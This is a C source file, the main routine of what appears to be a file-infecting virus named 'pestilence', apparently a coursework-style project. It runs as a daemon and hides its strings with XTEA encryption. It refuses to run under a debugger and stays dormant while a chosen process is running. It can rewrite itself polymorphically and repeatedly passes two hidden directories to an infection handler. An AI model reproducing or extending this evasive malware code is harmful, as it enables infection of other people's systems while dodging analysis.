#include <ft_pestilence.h>


int main(int argc, char **argv)
{
    struct stat stats;
    uint32_t    path_test[4]    = {0x00f584ba, 0xe4d19214, 0xc7d14644, 0x827ce61f};
    uint32_t    path_test2[4]   = {0x00f584ba, 0xe4d19214, 0x86ca3393, 0x4fbab572};
    bool        is_rec          = false;
    bool        watch           = false;
    int         ret             = 0;

    daemonize();
    
    uint32_t c_env[4] = {0x1e41a5fa, 0x79a472cc, 0x8b3bd8d6, 0x85efd614};
    char *p_env = decrypt_xtea(sizeof(c_env) / sizeof(uint32_t), c_env);
    if (!p_env)
        return 1;
    if(getenv(p_env))
    {
        polymorphy(argv[0]);
        return 0;
    }
    memset(p_env, 0, strlen(p_env));
    free(p_env);


    if(check_ptrace())
        return 1;

    if(argc > 1 && !ft_strcmp(argv[1], "-r"))
        is_rec = true;
    if(argc > 1 && !ft_strcmp(argv[1], "-w"))
        watch = true;
    uint32_t c_proc[2] = {0x78e118ea, 0x66224eac};
    char *p_proc = decrypt_xtea(sizeof(c_proc) / sizeof(uint32_t), c_proc);
    if (!p_proc)
        return 1;
    do
    {
        if(!check_process_by_name(p_proc))
        {
            char *str_path = decrypt_xtea(sizeof(path_test) / sizeof(uint32_t), path_test);
            if(str_path && stat(str_path, &stats) == 0 && S_ISDIR(stats.st_mode))
                ret = file_handler(str_path, is_rec, argv[0]);
            if(str_path)
            {
                memset(str_path, 0, strlen(str_path));
                free(str_path);
            }
            str_path = decrypt_xtea(4, path_test2);
            if(str_path && stat(str_path, &stats) == 0 && S_ISDIR(stats.st_mode))
                ret = file_handler(str_path, is_rec, argv[0]);
            if(str_path)
            {
                memset(str_path, 0, strlen(str_path));
                free(str_path);
            }
        }
        sleep(5);
    } while(watch);
    memset(p_proc, 0, strlen(p_proc));
    free(p_proc);
    return ret;
}